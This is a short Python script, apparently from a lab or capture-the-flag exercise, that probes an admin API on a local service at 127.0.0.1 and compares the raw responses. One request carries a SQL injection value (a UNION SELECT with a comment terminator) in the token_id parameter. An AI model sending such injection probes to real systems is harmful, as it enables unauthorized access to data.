import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# Let me look at the raw bytes of the admin response more carefully
# Maybe there's hidden data I'm not seeing
url = base + "/api/admin?token_id=" + quote("test")
req = urllib.request.urlopen(url, timeout=5)
body = req.read()
print(f"Raw response ({len(body)} bytes):")
print(repr(body))
print("\n---")
# Check if there's any difference between different token_ids
url2 = base + "/api/admin?token_id=" + quote("1' UNION SELECT 'injected'--")
req2 = urllib.request.urlopen(url2, timeout=5)
body2 = req2.read()
print(f"\nUnion response ({len(body2)} bytes), same={body == body2}:")
if body != body2:
    print(f"Diff found!")
    print(repr(body2))
else:
    print("No difference detected")
    
# Also try without token_id
url3 = base + "/api/admin"
req3 = urllib.request.urlopen(url3, timeout=5)
body3 = req3.read()
print(f"\nNo param ({len(body3)} bytes), same={body == body3}")

